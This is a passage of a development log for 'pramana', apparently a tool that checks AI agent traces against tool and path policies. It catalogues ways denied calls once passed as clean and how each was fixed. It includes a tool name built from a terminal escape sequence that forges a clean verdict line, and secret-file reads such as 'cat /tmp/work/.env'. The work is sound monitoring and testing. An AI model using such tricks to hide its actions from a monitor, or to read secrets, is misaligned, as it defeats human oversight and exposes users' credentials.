The comparison is now against `git show <generated_from_commit>:pramana.py` - the verifier the
deployed page actually serves - and a tree holding a newer `pramana.py` prints a note naming both
bytes, because the stamp after the commit names them. Two faults still fail: a record that disagrees
with the commit it names, and a record naming a commit that cannot be read in a clone that has it.

A shallow clone cannot read the named commit at all, and that is a third answer: exit 3, with the
sentence saying so. It reported it as a wrong record first - CI's `verify` job checked out one commit
deep, and the guard named a fault in `build.json` when the fault was the clone. The job fetches full
history now, so the question is answerable where it is asked.

## An export names its tool in the convention it uses

The same fault as the type word, one layer in. `ingest` read a span's tool from `gen_ai.tool.name` or
an `execute_tool.*` span name, which is OTel's own convention. The two exporters most people actually
use write it differently: OpenInference writes `tool.name` and marks the span
`openinference.span.kind=TOOL`; Traceloop writes `traceloop.entity.name`, marks it
`traceloop.span.kind=tool`, and puts the tool's name in the span name.

Measured before the fix, ingesting one span each and verifying against the shipped policy, which
denies email:

| export | evidence | verdict |
| --- | --- | --- |
| OpenInference span naming `email` | one **message** | within-policy, 0 violations, exit 0 |
| Traceloop span naming `email` | one **message** | within-policy, 0 violations, exit 0 |
| `execute_tool.email` | tool call | drift |
| `gen_ai.tool.name: email` | tool call | drift |

A denied call, exported by the tool most people use, reported clean. All three conventions produce a
tool call now, and a span marked as an LLM span is still a message.

## A tool call is a call whatever word the trace uses

The verifier classified a record by its literal `type` word and only knew three: `tool_call`,
`approval`, `message`. Every real SDK spells it differently - `function_call`, `tool_use`, `call`,
`invoke` - and a record whose word was unfamiliar was not a tool call to any check, so the checks
never ran on it.

Measured before the fix, against the shipped policy, which denies email and shell:

| record | verdict |
| --- | --- |
| `{"type": "call", "tool": "email", "args": {...}}` | **within-policy, 0 violations, exit 0** |
| `{"kind": "invoke", "tool": "shell", "args": {...}}` | **within-policy, 0 violations, exit 0** |
| `{"type": "tool_use", "tool": "email"}` | **within-policy, 0 violations, exit 0** |

A denied tool call, reported clean, because of the word in front of it. This is the one direction
that matters: the tool is what every check reads, so a record that names one is a tool call now,
whatever its type says. An `approval` is still an approval, and a record with neither a type nor a
tool is still a message.

The other half is unchanged and deliberate: a record with `role` and `text` and no type is a
chat-completions shape, so it reads as zero events and the run is `no-evidence`, exit 1 - never a
clean verdict over a record the verifier did not read.

## A guard green over the numbers it exists to check

`check_readme_row_numbers.py` compared the wrong numbers, twice over, and each layer alone reads as a
working guard.

**The filter.** `stated = {... if len(norm(n)) > 1}` dropped every single-digit figure before the
comparison, so a row stating 9 was never compared with a source saying 9. A sibling lane proved it in
both directions in one clone: `9 -> 8` accepted with "0 problems", `9 -> 77` caught with "1 problem",
and the checked-count differed by one, which was the tell. The exemption is now the two numbers the
comment is about - zero and one, which appear in prose about every file on the page - instead of the
shape of a number, because a real drift can be one digit.

**The column.** Removing the filter was necessary and not sufficient. `body` dropped the row's FIRST
cell, and that is where every row in this README states the figure it is about (`| **13** SARIF
results, 10 rules | ... |`). So the guard compared the prose cells and never the claim. The fixture
could not see it because it repeats its number in a prose cell too. Measured on the real README: the
old guard checked 38 numbers, the new one 69.

**What the second fix found.** Four rows state an event count in their first cell - "244.7 ms to read
and check 20,000 events" - while citing a pointer that carries the timing and not the count. They now
cite both pointers. That is what a guard green over the wrong column looks like from outside: four
rows that were never checked, on a page that has been read many times.

**The proof, and the trap in it.** In a clone, with the mutation committed, the row's `13` changed to
`12`: the old guard printed "0 problems", the new one "STALE ... states 12 and
results/measurement.json does not carry it". Two earlier attempts at the same proof - `4 -> 3` and
`4 -> 8` - were **accepted by both guards**, and that was not the guard failing: the source's number
set contained 3 and 8. A mutation to a value the source carries proves nothing. Check that the target
value is absent from the source the guard reads, or pick one the source cannot hold.

An identifier is not a claim either: `§5b`, `v1.7.7` and `utf-8` put digits in a prose cell that no
result file is supposed to carry, so they are scrubbed before the numbers are read.

## The page's busy state is painted before the check that blocks it

The verifier runs in the tab in one turn of the event loop. `Run verify` set the button disabled and
the status to "running", and then, in the same task, handed an 8.9 MB trace to pyodide - about 2.5 s
of blocking work measured in the live page on 2026-12-31 (`1 violation · 100000 events` in 2,517 ms
click-to-verdict, 20,000 events in 538 ms, 2,000 in 73 ms). The browser never got a turn between the
two, so it painted neither: the button stayed looking enabled and the status line stayed as it was,
and a click at that size read as a freeze.

The probe that found it was the panel itself at 100,000 events, with the DOM read while the run was
in flight: the disabled attribute was set and the status text was `running`, and a screenshot taken
in that window showed neither.

The fix waits one frame before the work, and a timer as well: a background tab is never granted a
frame, so waiting only on one would hold the run forever, which is a worse failure than the freeze it
fixes. `scripts/check_verify_paint.py` drives a real click through app.js's own handler against a
stub DOM and asserts the order a person sees - at least one frame granted before `_pramana_run` is
called - and then runs the same click in a tab that never gets a frame and asserts the run still
finishes. Both directions matter: a mutation that replaced the frame wait with `Promise.resolve()`
completed the run with 0 frames and fails the gate, and a fix that waited for a frame with no timer
would pass the first case and hang in the second.

A page that is slow is not a page that is broken, and this is the difference the gate keeps: the work
is still synchronous, and 100,000 events still take about 2.5 s in the tab. What the gate protects is
that the page says so while it happens.

## A clean verdict means the whole document was read

`0` is the code that lets a build go green, so it may only be given to a complete read. "Within-policy" is a claim
about what this tool saw, and a document it could not read in full does not get to borrow the word clean.

Measured before this rule, with `verify` on three documents: a LangSmith export was read as unrecognised evidence and
reported "partial evidence, 0 events, exit 1"; a file holding one record of an undocumented run type was unreadable
and exited 1; an empty trace exited 1. The first is a reader gap (the readers `ingest` had were not wired into
`verify` at all), and the other two were the code conflating "the agent did something wrong" with "I could not finish
reading", which are two different sentences to a CI job.

The codes now, and what each means:

- **0** within policy: every record in every file was read and classified, the evidence held at least one event, and no
  check fired at or above the threshold.
- **1** drift: a check fired at or above the threshold.
- **2** usage: a bad flag, a missing path, a directory where a policy belongs, an unwritable output. Nothing else - the
  doctrine this file has carried since the exit-code correction.
- **3** cannot decide: lines that did not parse, records the reader could not classify, a file it could not decode, or
  no events at all.

What is deliberately **not** a partial read, because a flag people pass by habit stops being a guard:

- a run of a documented non-tool type (`chain`, `llm`, `retriever`, `embedding`, `prompt`, `parser`): the export said
  what it was and the reader read it. It is declared as `evidence.not_modelled`, inside the report hash, and the run
  can still be 0.
- a tool call that carries no arguments: the document said everything it had about that call. The checks that read
  arguments have nothing to read, which `--coverage` already names, and `ingest` declares the count per file.

The report's own `verdict` field says "partial evidence" for these cases now. It used to say "within-policy" beside an
evidence section that said the read was not complete - two answers to one question, and the text verdict and the page
already gave the other one. Reports whose evidence is partial therefore change their hash; the `broken` example is one,
and FACTS §6 carries its new value.

`--allow-partial` accepts a partial read, `--allow-empty` accepts an empty one, `--allow-parse-errors` accepts lines that
did not parse. They are orthogonal: a document that is both partial and empty needs both flags, so no flag accepts a
condition its name does not say.

## One call is one call, and a check that could not fire says so

Three faults, each found by asking what the reader does with the events a real stream emits.

**A LangChain stream is four events about one call.** `on_tool_start`, `on_tool_end`,
`on_tool_error` and `on_tool_stream` share a `run_id`. Counting events makes one call read as up to
four, which is a wrong denominator for every budget in the policy. Counting starts alone - which is
what the first version did - makes a call depend on an event that a truncated stream, or a filter
that kept ends, can leave out: measured, a stream of `on_tool_end` and `on_tool_error` and no starts
gave **0 tool calls**, and the denied tool in it passed unseen. The reader now groups by `run_id`:
that same stream gives 2 calls, both caught as PRM-002, and a stream of three events for one run
gives 1 call with `"folded_events": {"on_tool_stream": 1, "on_tool_end": 1}`.

**A LangSmith run can arrive twice.** Measured: the same run in two files gave 2 calls, and one
document carrying both the `runs` and the `items` envelope gave 1 (the reader takes the first
envelope). The run's `id` is now what says one call, counted across the whole ingest, and the second
file reports `"duplicate_runs": 1` with a sentence on stderr. Overlapping pages of three distinct
runs across two files give 3.

**A call with no arguments hides a check.** A `select`-narrowed LangSmith query can return a run
without `inputs`, and a plain evidence record can name a tool with no arguments at all. The tool-name,
approval and budget checks still fire; a path or domain check cannot, because the evidence it reads is
not there. A guard that examined nothing must not read as a pass, so `ingest` counts them per file:
`"no_arguments": 2` in the summary and `2 of 2 tool call(s) carry no arguments, so a path or domain
check cannot fire on them` on stderr. The verdict on such a file still catches a denied tool name.

One bug found while testing the first fix: `seen = (state or {}).setdefault(...)` looked right and
did nothing, because an empty dict is falsy - every file got a fresh set. The cross-file test found
it; the same run in two files still counted twice until `state is None` was the check.

## A framework's export is read from the fields the framework documents

LangSmith and LangChain are what a stranger with a real agent exports from, and both were refused
with "error: no tool calls found in the input" and exit 2. Honest, and useless to the person most
likely to try this tool: they read it as "my export is empty" and stop.

Each reader takes the shape its own documentation gives, and nothing else. LangSmith stores a run
with `run_type`, `name`, `inputs`, `start_time` and `trace_id`, and a tool invocation is
`run_type: "tool"` - the query API returns them as `{"runs": [...]}` (legacy) or `{"items": [...]}`
(new), and the new one upper-cases the enum, so both cases are read. LangChain's `astream_events`
emits `event` of the form `on_[runnable]_(start|stream|end|error)` with `name`, `run_id`,
`parent_ids`, `tags`, `metadata` and `data`, and a tool invocation is `on_tool_start` with the tool
in `name` and its input in `data.input`.

Two decisions worth naming. A LangSmith run carries no agent, so its `trace_id` is the scope: one
trace is one agent run, which is what a budget and an approval are per, and a file of two traces is
two scopes rather than one agent that called forty tools. A LangChain event carries no agent at all
and none is invented - a made-up agent on a finding is worse than a default one.

What a reader cannot model is counted and named, in the summary and on stderr:
`"not_modelled": {"chain": 1, "llm": 1}` for the LangSmith file above, and the event names for a
LangChain stream. A file of 400 runs holding three tool calls must not read as a file of three
records, which is the same rule as `--coverage` and the export notes.

The tests use each framework's documented shape with a denied tool call in it and require the
verdict to catch it, which is the standard the OpenInference and Traceloop spans were held to.

## A wrapped export is read, and a document that already reads is not guessed at

Exports arrive wrapped: `{"events": [...]}`, `{"records": [...]}`. Measured before:
`{"events": [{"type": "tool_call", "tool": "shell"}]}` made `ingest` print "error: no tool calls
found in the input" and exit 2 - the sentence for an export holding nothing, when the records were
one key down. A stranger reads that as "my export is empty" and stops.

`unwrap_records()` reads the inner list when the top level is an object with exactly one key whose
value is a non-empty list of objects, and `ingest` only asks it after `detect_format()` has failed:
a document that already reads as an export is never unwrapped, because which of two top-level
things was the evidence would be a choice this tool made rather than a fact about the file. A
wrapper with two keys and a wrapper holding strings are both still refused, and the tests hold all
three cases.

The summary names what it read - `"format": "evidence in events"` - so the answer says where the
records came from rather than pretending the file was always a bare list.

## The text verdict is bounded, and the record is not

The text verdict is a reading surface and the report is the record: the page's table stops at 100
rows and says so, both exports stop at 200 and say so. The text verdict printed every finding, so a
trace of 5,000 denied calls printed 15,003 lines and 644 KB - and the verdict is the last thing it
prints, which means the line a reader came for is the first thing a truncating CI log loses.

Measured before: `verify` over that trace gave 15,003 lines / 644,038 bytes. After: 605 lines /
25,810 bytes, with one sentence naming the 4,800 findings that are in the report and the
`report_sha256` that names it, and the verdict line still last and intact.

`TEXT_FINDINGS` is 200, beside `EXPORT_LIMIT`, and the `--baseline` list uses it too. The test holds
both directions: the text is bounded and the JSON still holds all 5,000 -
`test_five_thousand_findings_print_a_bounded_text_and_a_whole_json`.

## An export says what it left out

Both exports stop at 200 findings, and neither said so. Measured before the fix: a report holding
250 findings produced a MISP event whose `info` line read "pramana policy drift for t (200
violations)" - the length of the capped list, so the export was not merely incomplete, it was wrong
about the size of the thing it describes - and a SARIF run carrying 200 results carried no word
about the other 50. A code scanner reading that SARIF shows 200 alerts and its reader believes
that is what the run found.

The probe was a trace of 250 denied calls, exported both ways and the two files read back with jq:
`(.runs[0].results|length)` gave 200 with no notification, and `.Event.info` gave 200.

`export_note()` builds one sentence - how many are in the export, how many the report holds, and
the `report_sha256` that names the whole record - and both exports carry it: MISP as one extra
attribute, SARIF as a tool-execution notification beside the parse-error note that already worked
this way. The MISP `info` line counts the report, not the export. A finding's `evidence` field had
the same fault one layer down, cutting at 200 characters without a marker; it goes through
`brief()` now and says how long the value was.

## A tool name keeps the spelling the evidence gave it, and the checks casefold it

The report and the evidence digest are supposed to say what the evidence said. `normalise()`
lowercased the tool name, so they did not: a trace whose tool was `"Shell"` was reported as `shell`,
and a trace whose tool was `"Shell"` and one whose tool was `"shell"` produced the same
`evidence.sha256` - `29b7fca218ba916d06b10b900bfcf19788f735981ea8e94330401ac9efae168e` for both,
measured. Two different files, one digest, which is the converse of the claim the page makes about
the hash: that it identifies the evidence.

The probe was a trace written the way a stranger's export could be - `{"type": "tool_call", "tool":
"Shell"}` - beside the same trace in lowercase, verified twice and the two digests compared.

The name is now kept as it arrived, and the comparison casefolds instead: `tool_key = tool.casefold()`
inside the check loop, for the deny list, the allow list, the write-name rule, the outbound set, the
approval scoping and the repeat signature, and `names_a_write()` is given a casefolded name where
`derive` reads one out of the evidence. `test_two_spellings_are_two_digests_and_each_is_reported_as_written`
holds the digests apart, and two more tests hold the case-insensitive matches that lowercasing used
to provide for free - a deny list naming `shell` still catches `SHELL`, and an approval recorded as
`EMAIL` still covers a call to `Email`.

## Evidence cannot drive the terminal

The text report is printed into a terminal and into a CI log, and a tool name comes out of the trace.
Measured before the fix: a tool_call whose tool name was `"\x1b[2K\r" + "verdict: within-policy  violations 0"`
made the report emit those bytes unchanged. A terminal receiving `ESC[2K CR` erases the line it is
on and writes over it, so the finding disappeared and the sentence the evidence supplied was what a
reader saw - the trace printing its own clean verdict under the tool it was caught using. A newline
in a value does the same thing to a log: the finding on one line, the reader's eye on the next.

`printable()` renders C0 and C1 controls, DEL, and the bidi overrides and isolates as their escapes,
and `brief()` goes through it, so every evidence value in a finding's sentence is covered; the
evidence-error line, the policy warnings and `policy-diff`'s clause column go through it too. The
JSON keeps the value as it arrived - `test_a_tool_name_cannot_erase_the_line_it_is_reported_on`
asserts the report emits no ESC and no CR, that exactly one line starts with `verdict:`, and that
the report's `tool` field still holds the raw characters.

The characters are shown rather than dropped, because a dropped character is a value that reads as
something it is not: the same reason `brief()` says how much it cut.

## A value out of the evidence is bounded in the line a person reads

The report has two surfaces: the JSON, which is the record and keeps every value whole, and the text
verdict, which is what a terminal and a CI log show. A tool name is evidence - it comes out of the
trace, and nothing in the trace bounds it. Measured before the fix: a 10,000-character tool name
produced a 10,036-character line in the text report, where every other line is under 80, and the
verdict a reader came for sat below a page of wrapped name.

The probe was a trace written the way a stranger's export could be: one tool_call whose tool name is
`"x" * 10000`. `awk '{print length}'` over the text report gave 10036, 10031, 79 - the third line is
the report's own width, and the first two are one finding's title and detail.

`brief()` now cuts an evidence value at 120 characters in the sentence and at 40 in a finding's
header line, and the cut carries the original length - `... (10000 chars)` - because a silent cut
reads as the whole value, which is the failure this guard exists to prevent, one layer down. The
JSON is untouched: `test_a_long_tool_name_is_cut_in_the_text_and_kept_whole_in_the_json` asserts the
text report's longest line is 200 characters or less and the report's `tool` field is still 10,000
characters long.

## The runner, and the guards it does not run

A sibling lane's `check_all` discovered its guards with a glob that matched itself: the outer run
executed `check_all` first, the inner run deleted the report and wrote its own rows, and the outer
run kept appending to a file the inner one had replaced. The symptom was a report that started at a
different row each run and always ended at the last guard, both times only the tail of the alphabet.
No guard ever failed, because there was never a wrong guard to find: the run was not the run it said
it was.

Underneath it was the general bug: **the exclusion existed but applied only to the count line, not
to the run.** An exclusion in the reporting is a comment; only an exclusion in the run is a decision.

This repository's `check_all` has an explicit list, so it cannot run itself - and that gives it the
mirror-image hole. Five `scripts/check_*.py` were on disk and in no list, and a sixth added later
would have been run by nothing, silently, because nothing compared the directory to the list. Both
shapes are now closed:

- `GUARDS` is the run; `EXCLUDED` is every guard that does not run here, each with the reason and
  the place it does run instead (precommit.py at the staged snapshot, or CI).
- `unaccounted()` compares the directory to both lists. A guard in neither fails the run, and so does
  an exclusion naming a guard that is no longer on disk - a reason that outlived its guard is how a
  deleted guard hides.
- The exclusions are printed before the rows, so a reader who sees twelve green rows also sees the
  five that did not run here.

The same shape was in the mark: `gate_marker.write(HERE, gates=len(ORDER) if "ORDER" in dir() else 0)`
wrote **0 on every run**, because there is no `ORDER` in that module, and nothing read the field back.
A field nothing reads is a comment. The count is now the number of gates the run executed, and
`gate_marker.problem()` refuses a mark that records none.

## A gate that writes during a check

A check that mutates the tree it is checking is not idempotent: two runs on the same commit can
disagree, and the second run's green says nothing about the first run's red. The natural reaction to
that red is to re-add and re-run, which hides it.

A sibling lane found its mutation harness writing a broken number into the real artefact and
restoring in a `finally`. A `finally` covers a normal exit and an exception; it does not cover a
kill. Measured there: killed mid-run, the page kept the planted number, and the next gate run read the
tree the previous one had corrupted. The fix worth copying needs no signal
handler at all: **mutate a scratch copy of the tree, never the tree itself.**

Measured here 2026-12-31, the cheap sweep, twice: every tracked file hashed before and after a full
`check_all` run, on a clean tree and again with an edit staged. 84 tracked files, nothing changed
either time, no untracked file appeared. The one writer in the gate set is `render_figures.py`, and
it runs as `--check`, which computes the document and compares it rather than writing it; the only
paths that write are the explicit `--write` ones.

## The file that is the product is written by rename, and read back

`stamp_build.py` wrote the page with `io.open(PAGE, "w").write(html)`, which truncates before it
writes. The site is served straight from this branch, so a kill between the truncate and the write is
a live site with an empty `index.html` until the next deploy. Both stamped files are now written to a
temporary name beside themselves and renamed over the original: a reader sees the old page or the new
one, never half of either.

The check that the write took was `assert stamped() == target`, which is two faults in one line. An
`assert` disappears under `python3 -O`, so the verification could be absent without anything saying
so; and it read only the page, so a page that took the stamp while `build.json` did not was a silent
disagreement between the two files a reader compares. `verify_written()` now reads both back and
names the one that disagrees, and the run exits 1 rather than printing "stamped".

## A refusal reads the state back before it speaks

A sibling lane's landing tool reported `inflate: data stream error ... loose object is corrupt` and
refused - but the commit had been created. The next run redid the work, and the run after that
disagreed with both. **A refusal that is not true is worse than a pass**, because the work is now in
two places and the history says one.

So a non-zero exit from `git commit` is a claim, not a fact. `commit.py` reads the repository back
before it says anything: if HEAD moved, the message is "git reported a failure, but HEAD moved:
commit `<sha>` exists, nothing needs redoing", with `git fsck --connectivity-only` beside it. If HEAD
did not move, then nothing landed, and now that sentence has been checked.

The same rule applies to the guard that refuses nothing: `check_staged.py --intends-all` on a tree
identical to HEAD returned 1 - "named no files, so there is nothing to check". That is a true
statement about a clean tree, not a fault, and a guard that is red on a clean tree is a guard people
learn to ignore. It prints "nothing staged, nothing to check" and returns 0. The refusal it exists
for - files named, a file in the tree and not in HEAD - is unchanged.

## A check belongs in the gate that runs when its question can be answered

`check_commit_identity.py` asserts the identity of the clone that is making a commit, so it runs in
`precommit.py`, at the moment a commit is made, and not in `check_all`. That is deliberate: since the
aggregate inherits 3, a 3 under `check_all` would mean no mark and no commit, which is the right
consequence before a commit and the wrong one in a sweep.

The same branch also had two situations sharing one answer, and they deserve different ones:

- **Nothing staged, and what a commit here would inherit is not the owner's** - a clone that would
  author the next commit as somebody else. 3: the question applies and cannot be answered from here.
- **Nothing staged, and the inherited identity is the owner's** - a machine whose global identity is
  correct. That is a clean tree with a plain answer: 0, with a sentence saying it inherits the
  owner's identity. It returned 3, so a correctly configured machine was told its clone could not be
  judged, and `precommit` would have refused a commit there for no fault.

## A clause that cannot fire is named, not dropped

Written by hand the way a clause is spelled in most policy languages, `deny: [{"tool": "shell"}]` was a denial that
denied nothing: the check compares tool names as strings, the object never matched, and a `shell` call reading a private
key came back **within-policy, exit 0, no warning**. The policy allowed `shell` and denied it in the same breath, and the
run reported the cleanest answer the tool can give.

Found by writing the policies a stranger writes by hand - non-string entries in `allow` and `deny`, a limit as `"12"`, a
path as a string rather than a list, `data` as `null`, `declared` as a list. Most of those were already refused or
warned about; the tool lists were not, and the deny direction is the dangerous one: an allow entry that cannot match
makes the tool *stricter*, while a deny entry that cannot match is a hole.

The same pass found `forbid_secret_egress: "false"`, which Python reads as a non-empty string and therefore as **on**.
That over-reports rather than under-reports, but a reader who wrote "false" has no way to see which reading they got, so
the warning now names it: `read as on, so the check fires`.

Both are warnings, not errors, which follows the section's own precedent: a policy that declares nothing is a warning
and exit 0, because the evidence was read completely and the policy was understood - it just checks less than its author
may think. The warning prints above the verdict, on stderr, and travels in the report's `policy.warnings`, which is what
the page renders as its policy-notes block. A gate that reads only the exit code still gets 0 here; the sentence that
says why is the first line of the run.

## A space in a name is a clause that cannot fire

`deny: ["shell "]` - one trailing space, invisible in the editor and in the diff - denied nothing, because the tool
check compares names exactly. A policy that allowed shell and denied `"shell "` returned **within-policy, exit 0, no
warning** for a shell call reading a private key. Same family as the object entry above, found by the same pass: the
reader's intent is in the string and the string is not what the check compares.

The path clauses have the same shape and the higher stakes: `read_deny: ["**/.env "]` matched nothing, and a read of
`/tmp/work/.env` came back clean. That pattern is the only thing standing between a trace and a private key.

Both now warn, naming the entry with `repr` so the space is visible in the message itself, and saying which direction the
hole opens: a deny entry denies nothing, an allow entry allows nothing. The matching is left exactly as it was - a
warning, not a silent repair - because the tool has no business deciding that a name with a space in it was a typo when
the author may have meant something the check cannot express.

## Every clause that names a tool is checked for names it cannot use

The three faults above were one shape seen three times, so the guard is one loop over every list the policy uses to name a
tool: `allow`, `deny`, `write`, `read`, `network`, `outbound`, `require_approval`. Each entry that is not a string, or that
carries a leading or trailing space, gets a warning that says which way the hole opens.

The third instance is the one that decided the shape. `require_approval: [{"tool": "write_file"}]` let a `write_file` call
through with nothing said, and the same trace with the name spelled correctly fires **PRM-008**. A clause that requires
approval, silently not requiring it, is the fault this tool exists to prevent - and it arrived through the policy reader
three times in one evening because the evidence side had had all the attention.

Probed and clean, kept here so a later pass does not redo it: `tools.network` holding an object still fires PRM-005,
because the domain check classifies a call by what it does rather than by that list; `tools.outbound` holding an object
still fires PRM-009, for the same reason; a non-string `allow` entry only makes the check stricter.

## A skip written inside a `bash -e` step never runs

The timing job's step says in a comment that exit 75 from the load gate is a skip, not a failure. The step then wrote

```yaml
run: |
  python3 scripts/check_load_spread.py
  code=$?
  if [ "$code" = "75" ] || [ "$code" = "3" ]; then ... exit 0; fi
```

and the runner's default shell is `bash -e`, so the first non-zero exit ends the step: `code=$?` and everything under it are
dead lines, and a busy runner turns the job red for exactly the reason the comment says it will not. It stayed hidden for
as long as no runner was busy enough to return 75. Found on 2026-12-31 by reading the CI result of a push rather than
trusting the local suite - `timing=failure` with no output, and the workflow was the only place the failure could live.

`check_workflow_skips.py` (gate 18) does not grep for the pattern. It takes the body of every step that names 75 or 3 as a
skip, puts a `python3` on PATH that exits with that code, runs the body under `bash -ec` the way the runner does, and
requires exit 0. Run against the old form it reports both 75 and 3 as failures; against the fixed form it passes. A step
that names no skip at all makes it exit 3, because a gate that found nothing to check has not passed.

The fix in the workflow is `code=0` then `python3 ... || code=$?`, which `set -e` cannot swallow.

## A sentence may not contradict the number beside it

The policy-edit pane prints a head - "1 clause edited, 1 -> 0 findings on the same evidence" - and a line under it. The
line said "that edit changed no finding on this evidence", because the branch tested whether any finding was **opened**,
and a closed finding is not an opened one. Measured on the live page: dropping a denial took the findings from 1 to 0 and
the pane said nothing had changed, two lines under a number that said it had.

The line now names the close: "that edit closed 1 finding on this evidence and opened none", and keeps the old sentence
for the case where the count really did not move. The click harness gained a `gap-closed` mode that drives two runs and
one diff through app.js and asserts the rendered pane - the close named, the old sentence absent - because a text match on
the source would pass on a page that never showed the line.

## Clearing the runs clears the pane and the buttons with it

Measured on the live page: after **Clear**, the rail was empty and said "No runs yet", the pane still showed the verdict of
the run that had just been cleared, and **Copy report JSON** and **Download report JSON** were still on offer. Clicking
either did nothing and said nothing - two controls for a report that no longer existed.

Clearing is a statement that there is no run, so the pane returns to its "Nothing run yet" line and both buttons hide. The
click harness gained a `clear-resets` mode: it runs once, clicks the real Clear handler, and requires the idle line, both
buttons hidden and the rail's empty message visible.

## A verdict may not be stated in a form that a caveat elsewhere contradicts

One rule sits under the three page fixes of 2026-12-31, and it is worth stating on its own: the verdict line and
the notes beside it are **one statement to a reader**, not two. A verdict that is only true when the block above it is
also read is not a verdict.

The three, in the order they were found: a partial read that showed a clean-looking verdict word (`partial evidence`
now, and the word carries the doubt); a parse-error line that said nothing about the exit code the command line
returns; and `Within policy. Nothing in this evidence breaks a declared clause.` printed directly under a policy warning
saying a deny clause denied nothing. Each was true word by word, and each let a reader walk away with "clean".

So a change to any verdict surface has to answer one question before it lands: **does any other line on this pane, or in
this run's output, say something a reader would take as contradicting it?** If it does, one of the two lines changes. A
test for it asserts what the surface renders, not what the source says: a text match on `app.js` passes on a page that
never showed the line.

## A path pattern that is not a string denies nothing

The tool clauses got this guard first; the path clauses had the same hole and the higher stakes. `read_deny:
[{"path": "**/.env"}]` matched no path at all, so a read of `/tmp/work/.env` came back **within-policy, exit 0, no
warning**, with that entry the only thing standing between the trace and the key. `[0]` did the same. The `write_allow`
direction is stricter rather than a hole, and the sentence says so in either direction.

## A diff says which of the two policies carries a clause that cannot fire

`policy-diff` answers "what changed", and a clause that cannot fire is unchanged in both policies: adding
`deny: [{"tool": "shell"}]` shows as an added clause and a reader concludes shell is now denied. It is not. The command
now prints `old policy warning:` / `new policy warning:` for each clause the policy cannot use, and the exit code is
untouched, because judging a policy is what `lint` is for.

## A policy that names one key twice is refused, on both surfaces

`{"deny": ["shell"], "deny": ["email"]}` is a merge artefact, or an edit that left the old line above the new one. Python
keeps the last one, so the shell denial a reader can see in the file was not in the policy the verifier read, and the run
came back **within-policy, exit 0, no warning**.

The evidence reader has refused a repeated key since the first one it met - "the first reader and the last reader of this
line disagree about its value, so it cannot be evidence" - and the policy reader had no such rule. It does now, through
one function, `parse_policy_text`, which `load_policy` and the page's bootstrap both call: the page must not answer a
policy the command line refuses, and before this it parsed the pasted text with `json.loads` and would have shown a
verdict the command line would never print.

The refusal is exit 2, the same code as a policy that is not valid JSON, and the sentence names the key and what would
have happened: the last one wins silently, so the clause a reader sees may not be the clause the tool reads.

## A path argument that is the wrong kind of file gets a sentence, not a traceback

`--baseline reports/` - the folder the reports live in, rather than one of them - answered with `IsADirectoryError` and a
Python traceback. A traceback is the tool admitting it did not consider the input; the reader gets no sentence and no
exit code they can act on. It now says "baseline is a directory, not a report: reports/" and exits 2, the code for a bad
path argument.

The same read had the same gap for a baseline saved as UTF-16 or with a stray byte: `UnicodeDecodeError` and a traceback.
It says "baseline is not UTF-8 text" with the reason and exits 2. A baseline is a report this tool wrote, so it is UTF-8;
refusing with a sentence is the honest answer, and the decode that tolerates UTF-16 stays where it belongs, on the
evidence and the policy, which people write in other editors.

## A file that cannot be read is a sentence, not a traceback

A symlink pointing at itself - the thing a person makes by accident while tidying a folder - answered `verify` with
`OSError: [Errno 40] Too many levels of symbolic links` and a Python traceback. Every other bad path in the tool has a
sentence and exit 2; this one did not, because the read was the one place that trusted the filesystem.

It now says "cannot read <path>: Too many levels of symbolic links" and exits 2, the code for a bad path argument. The
sweep that found it ran every command with a directory where a file was expected as well: `lint`, `policy-diff`, `verify`,
`export`, `ingest`, `derive` and `--baseline` all answer with a sentence now, and the baseline and the evidence read are
the last two that did not.

## A record that names its tool in `name` is still a call

The OpenAI Responses API writes `{"type": "function_call", "name": "shell", "arguments": "..."}`. Read as evidence it
produced two events with an empty tool, `tool_calls: 0`, and **within-policy, 0 violations** against a policy that denied
both names - a clean answer over a trace that named two denied tools. The type word said call, the name was one key
over, and the reader looked only at `tool`.

A record whose type is a call word (`tool_call`, `function_call`, `tool_use`, `call`, `invoke`, `tool_invocation`) and
which carries no `tool` now takes its name from `name`, `tool_name`, `function_name` or `function.name`. `name` is read
that way only when the type is a call word, because on a message the same key is the speaker - a message naming "Ada" is
not a call to a tool called Ada.

## The arguments are read whatever the SDK calls them

The tool name was the first half; the payload is the second, and the path rules read the payload. Measured on one policy
with `read_deny: ["**/.env"]` and a denied `shell`:

| shape | before | after |
| --- | --- | --- |
| `{"type": "function_call", "arguments": "{\"path\": \"/tmp/work/.env\"}"}` | within-policy | PRM-004 |
| `{"type": "tool_use", "input": {...}}` | PRM-004 | PRM-004 |
| `{"type": "tool_use", "tool_input": {...}}` | within-policy | PRM-004 |
| `{"function": {"arguments": "..."}}` (LangChain nested) | within-policy | PRM-004 |
| `params`, pramana's own `args` | PRM-004 | PRM-004 |

Two faults in one: the key names (`tool_input` was not read at all, and a nested `function.arguments` was invisible), and
the quoting. `PATH_KEY_RE` matched `path:` and never `"path":`, so arguments written as a JSON string - which is what the
OpenAI Responses API and every chat-completions writer produce - reached the reader as text no pattern matched. Both are
fixed, and the arguments that arrive as a JSON string are parsed and flattened so the pattern sees `path=/tmp/work/.env`.

The test is the pair as well as each shape: a record naming a denied tool with a denied path in `tool_input` gives
**PRM-002 and PRM-004**, not one of them.

Not covered, and worth saying: a shell *command* that names a denied path (`cat /tmp/work/.env`) still raises only the
denied-tool finding. The path rules read a path argument, and a command string is not one; whether they should parse one
out of a command is a new check, not a repair.

## Two flags at once both take effect

A flag that returns early can switch off another flag, and the person passing both never learns which one ran. The
defect, found in another tree the same night: `if args.check_states: ... return` ran one check and returned before the
other, so a planted-fault case went from catching the fault to passing it - not because the guard weakened but because a
flag silently disabled another, and nobody had ever passed both.

Gate 19, `check_flags_additive.py`, passes two flags at once and requires **both effects in the output**, not the exit
code alone: an exit code can be right for the wrong reason. Five pairs: `--coverage --json` (the report parses and the
coverage reading is in it), `--baseline --coverage` (both lines print), `--allow-partial --fail-on none` (0, both
applied), `--report --json` (the file and stdout hold the same hash), `ingest --strict` (the summary prints and 3 is
returned).

It takes a copy of `pramana.py` as an argument so it can be shown to fail. With the baseline line made conditional on
`--coverage` - the exact shape of the defect - it reports "verify --baseline --coverage: expected the baseline line and
the coverage line, got exit 0". A guard never seen to fail is a guard nobody has tested.

A scan of every `if args.X` block that reaches a return in `pramana.py` found nine, and all nine are failure returns or
the function's final exit path; the gate is what keeps that true rather than the scan.

## A command that reads a denied path is a read of a denied path

A policy that allows `shell` and denies `**/.env` says "run commands, never touch my secrets". Under it, `cat
/tmp/work/.env` fired **nothing**: the tool is allowed, so PRM-002 had nothing to say, and PRM-004 read a path argument
